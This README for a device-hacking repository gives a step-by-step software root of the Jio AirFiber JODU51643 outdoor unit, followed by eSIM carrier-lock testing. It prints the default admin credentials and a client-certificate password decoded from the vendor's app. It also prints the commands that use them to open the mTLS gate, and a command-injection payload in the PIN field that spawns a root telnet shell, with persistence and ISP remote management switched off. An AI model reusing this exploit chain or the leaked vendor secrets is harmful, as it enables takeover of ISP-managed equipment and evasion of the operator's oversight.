# JODU51643 — software-only root (first known public run)

Root a **JODU51643** with no soldering, no case opened, no firmware flashed — verified
on `JODU51643_REL_29_00_00_S`, and the community script it uses also matches the
`REL_31` static analysis.

> ⚠️ **For educational purposes only** — and only on a unit you own.

Access came from **three doors that had to open in order** — each was invisible
until the one before it opened:

```mermaid
flowchart TB
    A["Sealed box: ethernet sends nothing,<br/>USB-C never enumerates,<br/>BLE pairs but PAN is dead"] --> B["Door 1: patched af-helper<br/>(drops the CCCD requirement)"]
    B --> C["PAN up — ODU answers at<br/>10.130.250.211:443"]
    C --> D["443 gated: 403 everywhere,<br/>308 redirect to :4443 mTLS"]
    D --> E["Door 2: client cert from the JioHome JFE<br/>app (proxy.p12, reversed p12 password)"]
    E --> F["mTLS login → enable_gui → 443 open"]
    F --> G["Door 3: PIN-injection script<br/>(pin_code field reaches a shell)"]
    G --> H["telnet :2323 root → SSH key, ACS off,<br/>Router mode, debug WebUI, adb root"]
```

## The box

| Fact | Value |
|---|---|
| Model | JODU51643 — Jio AirFiber ODU, **Sercomm**-built |
| Modem | Fibocom FG170-IN (SDX65 class), LGA — no slot, no USB host |
| Stock attack surface | Ethernet: zero frames sent. USB-C: never enumerates. BLE: pairs, but the PAN service is dead without the app flow. WebUI: exists but gated |
| Public documentation before this | None — no teardown, no unlock run, no root |

## What you need

- An **Android phone** within BLE range of the ODU, with Termux (sshd on :8022)
  and wireless adb — everything runs from the phone; a laptop is just a
  comfortable screen
- The **af-helper app, patched** — stock af-helper hard-requires a CCCD
  descriptor the 51643's GATT table doesn't have, so it refuses to connect.
  `afhelper-51643-patch/OduBleSession.java.patch` (in this folder) drops that
  requirement — apply instructions in its README
- A clone of `Frozenxc/JioAF` — this uses `devices/51643/jio_odu_unlock.py`
- The **JioHome JFE app** installed on the phone (it carries the client
  certificate for door 2)

## Door 1 — bring the Bluetooth PAN up

The ODU's ethernet sends nothing and USB never enumerates, so the only way in is
the Bluetooth Personal Area Network the installer's app uses.

1. Power the ODU via its PoE injector. If it's wedged (BLE pairs but
   "Bluetooth tethering is unavailable"), fix it with a **pinhole factory
   reset ~10 s** while powered — after the clean boot it rejoins the PAN on its own.
2. On the phone: patched af-helper → **Connect** → confirm pairing → allow
   Bluetooth tethering.
3. Healthy result: phone gets `10.130.250.96/24`, the ODU answers at
   `10.130.250.211:443`.
4. Health check from Termux:

   ```sh
   curl -sk 'https://10.130.250.211/cgi-bin/app/account/auth' -X POST \
     -H 'Content-Type: application/json' \
     -d '{"usr":"Admin","pwd":"Jiocentrum","model":"JODU51643"}'
   ```

   `{"result":true}` + a `QSESSIONID` cookie = healthy. `msg_id:19` = wedged
   (factory reset). **HTTP 308 to :4443 = the lock — door 2 next.**

## Door 2 — the 4443 mTLS gate (the door nobody had documented)

After a factory reset the WebUI comes up **closed**: everything on 443 returns
403, and `/cgi-bin/app/*` redirects (308) to port **4443** — the eSIM LPA proxy.
Its server cert is `CN=LPAProxy-ODCPE` under the **Jio Internal CA**, and the
handshake demands a *client* certificate from the same chain — Jio's
field-diagnostic channel. The client identity ships inside the JioHome JFE app.

1. Pull the APK off the phone:

   ```sh
   adb shell pm path com.jio.home.jfe
   adb shell 'cp <path>/base.apk /sdcard/jfe.apk'
   adb pull /sdcard/jfe.apk
   ```

2. Inside it: `assets/proxy.p12` + `res/raw/rootca.pem`. The p12 password isn't
   stored — the app decodes it at runtime from a dex constant
   (`==AJlUlM1ADOymoejfHcbVGcj1mLa0WY5j2U:`) through `jd/s.a`: per char,
   `a`→`y`, `b`→`z`, `c`–`z` → −2; drop the last char; reverse the string;
   then base64-decode. Result: `Shyam2.Maheshwari080525#$`.

3. Extract the cert and key:

   ```sh
   openssl pkcs12 -in assets/proxy.p12 -clcerts -nokeys -out jfe_cert.pem \
     -passin 'pass:Shyam2.Maheshwari080525#$'
   openssl pkcs12 -in assets/proxy.p12 -nocerts -nodes -out jfe_key.pem \
     -passin 'pass:Shyam2.Maheshwari080525#$'
   ```

   (`CN=client-LPAProxy-ODCPE`, valid 2025→2031.)

4. Open the gate:

   ```sh
   B="https://10.130.250.211:4443"
   SID=$(curl -sk -m 15 --cert $HOME/jfe_cert.pem --key $HOME/jfe_key.pem \
     "$B/cgi-bin/app/account/auth" -X POST \
     -H 'Content-Type: application/json' \
     -d '{"usr":"Admin","pwd":"Jiocentrum","model":"JODU51643"}' \
     -D - -o /dev/null | tr -d '\r' | grep -i set-cookie \
     | sed 's/.*QSESSIONID=\([0-9a-f]*\).*/\1/')
   curl -sk -m 15 --cert $HOME/jfe_cert.pem --key $HOME/jfe_key.pem \
     -H "Cookie: QSESSIONID=$SID" \
     "$B/cgi-bin/app/esim/enable_gui" -X POST \
     -H 'Content-Type: application/json' -d '{"enable_gui":true}'
   # -> { "result": true }   — an empty body {} is refused (msg_id 32)
   ```

   443 now serves the whole Sercomm realm again, and the enable survives reboots.

> [!WARNING]
> The ODU may reboot on its own right after the factory reset — the ACS
> handshake fires over the active eSIM profile once its clock syncs. Plan for
> it; the unlock turns ACS off, which stops the remote reboots for good.

## Door 3 — the PIN-injection unlock

With 443 open, run the community script — written Dec-16 for exactly this model,
this was its **first recorded run on real hardware**:

```sh
cd ~/JioAF
python3 devices/51643/jio_odu_unlock.py \
  --host 10.130.250.211 --password Jiocentrum --no-reboot
```

What it does, step by step:

- Logs in to the Sercomm realm (`/data/login.json`, HMAC password)
- **The injection:** `POST /data/settings_cellular_pin_management.json` with
  `pin_code=0,1234$(busybox telnetd -l /bin/sh -p 2323 …)` — the PIN field
  reaches a shell → **telnet :2323 opens** (the success marker), `uid=0(root)`
- Then applies persistence from the root shell: SSH on :22 with your key
  (`PermitRootLogin`, pubkey into `/root/.ssh`), **ACS/TR-069 off**
  (`EnableCWMP=0` — Jio can no longer push config or reboot it), Router mode,
  `build_type=debug`, WebUI JS patches (hidden pages restored), then `oam save`

Finish with a reboot so Router mode fully takes effect:

```sh
ssh -i ~/.ssh/odu_key -p 22 root@10.130.250.211 "/usr/bin/sercomm_cli -e reboot"
```

## What access gives you (all verified post-reboot)

| Door | How | Result |
|---|---|---|
| Telnet | `telnet <odu> 2323` | root shell |
| SSH | `ssh -i ~/.ssh/odu_key -p 22 root@<odu>` | root, key-only |
| USB-C adb | plug into a laptop → `adb shell` | **root** — `adbd` runs as root under `build_type=debug`; phone-free management, no PAN needed |
| WebUI | `https://<odu>` on the PAN | unlocked, debug pages visible |
| Config | `sercomm_cli` / `oam` | read-write, saved |

## SIM unlock — what was actually proven (2026-12-22)

A non-Jio eSIM profile was installed and enabled on this unit's "Jio-only" eUICC.
Every lock gate we feared turned out open; the only thing unproven is a live
foreign-network attach — an RF-coverage question, not a lock.

| Gate | Verdict | Evidence |
|---|---|---|
| eUICC accepts a non-Jio profile | ✅ proven | `QRF-SPEEDTEST` downloaded from `rsp.truphone.com` |
| Firmware lets it enable | ✅ proven | `esim_manager -e 4` → `profileState = enabled` |
| Modem adopts the foreign IMSI | ✅ proven | `AT+CIMI` → a Truphone IMSI starting `204083` (PLMN 204 = Netherlands) |
| Free PLMN scan | ✅ proven | `AT+COPS=?` ran — only `IND-JIO 405857` audible at the bench |
| Foreign network attach | ⏳ unproven | `+CREG: 0,2` = legitimately searching, not refused — zero non-Jio signal in range; needs a location where Airtel/VI is audible |
| `AT+COPS` mode writes | ❌ gated | `AT+COPS=0` returns `ERROR` — Jio's stack owns registration mode; all reads (`COPS?`, `COPS=?`, `CREG?`, `CSQ`, `CIMI`) work |

### What the eUICC held after the install (`esim_manager -l`)

| # | ICCID | Provider | State |
|---|---|---|---|
| 0 | 89000123456789012341 | GSMA TS.48 XOR test | disabled |
| 1 | 89001010001234567004 | GSMA TS.48 Milenage test | disabled |
| 2 | 89918570… | Jio | disabled |
| 3 | 89918570… | Jio | disabled (was enabled until `-e 4`) |
| 4 | 89444765… | **Speedtest Travel / BetterRoaming** | **enabled** |

The eUICC reports a real EID (device-unique, omitted here) and 5 profile slots.
The Jio profiles were untouched — restore with `esim_manager -d 4;
esim_manager -e 3`.

### Facts learned doing it

- **The download ran without box internet.** The box had no route and an empty
  `resolv.conf`, so one TLS connection was tunneled through adb:
  `/etc/hosts` bind-mount pointing `rsp.truphone.com` at `127.0.0.1` →
  `adb reverse tcp:443 tcp:8443` → `socat` on the laptop → real TLS.
  Proof: `curl -v https://rsp.truphone.com` on the box showed the real cert.
- **Working invocation:** `esim_manager -a "1$rsp.truphone.com$QRF-SPEEDTEST"` —
  the activation-code argument is the **bare GSMA token** (the part after
  `LPA:`); `LPA:1$…` and other forms fail with "Activation code not as
  expected format".
- **`-e` takes the slot index, not the ICCID** — `-e <iccid>` silently does
  nothing. `-o` (log path) is `Not implemented` on this build; live log is
  `/data/jio_esim_lpa.log`. Lock file: `/tmp/jio_esim_manager.Lock`.
- **EID policy is server-side.** A second free code (`QR-G-5C-…`,
  BetterRoaming) got a real GSMA refusal over ES9+ — `subjectCode 8.1.1 (EID),
  reasonCode 3.8 "Refused"` — that code is EID-locked. `QRF-SPEEDTEST` is
  EID-open. The free-code pool works; pick the EID-open ones.
- **LEDs are honest.** Power red + 5G orange while the foreign profile hunted
  for a partner = "no usable service", matching `+CREG: 0,2` and `CSQ 99,99` —
  not a fault.

### To finish the attach test

Move the ODU somewhere a non-Jio carrier is audible and watch `AT+CREG?` go
`0,1`/`0,5` and `AT+COPS?` show a non-Jio PLMN — or install any India travel
eSIM (any provider QR → `1$…` token) through the same tunnel.

## Other things root proved on our unit

- **The 10 M ethernet cap is a hardware fault** — PHY pair-3-6 damage on this
  unit, not a software limit. (Yours may differ — that fault is ours.)

## Gotchas (each one cost time)

- **Termux has no `/tmp`** — redirect files to `$HOME`.
- **`~` doesn't expand inside a shell variable** — use `--cert $HOME/...` or
  curl fails with "problem with the local certificate".
- **The 4443 session and the 443 session are separate realms** — a QSESSIONID
  from one does not authorize the other; the unlock script logs into 443 itself.
- **`enable_gui` needs the exact body** `{"enable_gui":true}` — `{}` is refused.
- **Termux sshd dies when the phone dozes** — wake it over adb before driving
  anything interactive.
- **Ethernet in Router mode** needs `eth0` added to `bridge0` by hand until the
  modem data path is up, and TX stays dead until the modem has a PDP context —
  the unit needs a 5G serving cell.

## What's still open on this model

- The calls/SMS bridge in [52140/calling/](../52140/calling/) is **untested
  here** — the Fibocom modem's AT channel is a different tool than the 52140's
  `lux_atc`, so `AT+CSIM` answering is the first thing to check after root.
- Whether the PIN injection survives Jio's `REL_31` build on real hardware —
  verified only against its static analysis.

## Sources

- `Frozenxc/JioAF` → `devices/51643/jio_odu_unlock.py` + `docs/models/51643.md`
  (the unlock script and model guide — PR #9, merged 2026-12-16)
- `wpfyorg/af-helper` source (the app + the `enable_gui` payload)
- JioHome JFE APK v1.0.27 (`proxy.p12`, `rootca.pem` — reversed with androguard)
- `dc-voltage/JODU51643-fg170-in-research` (REL_31 static analysis)
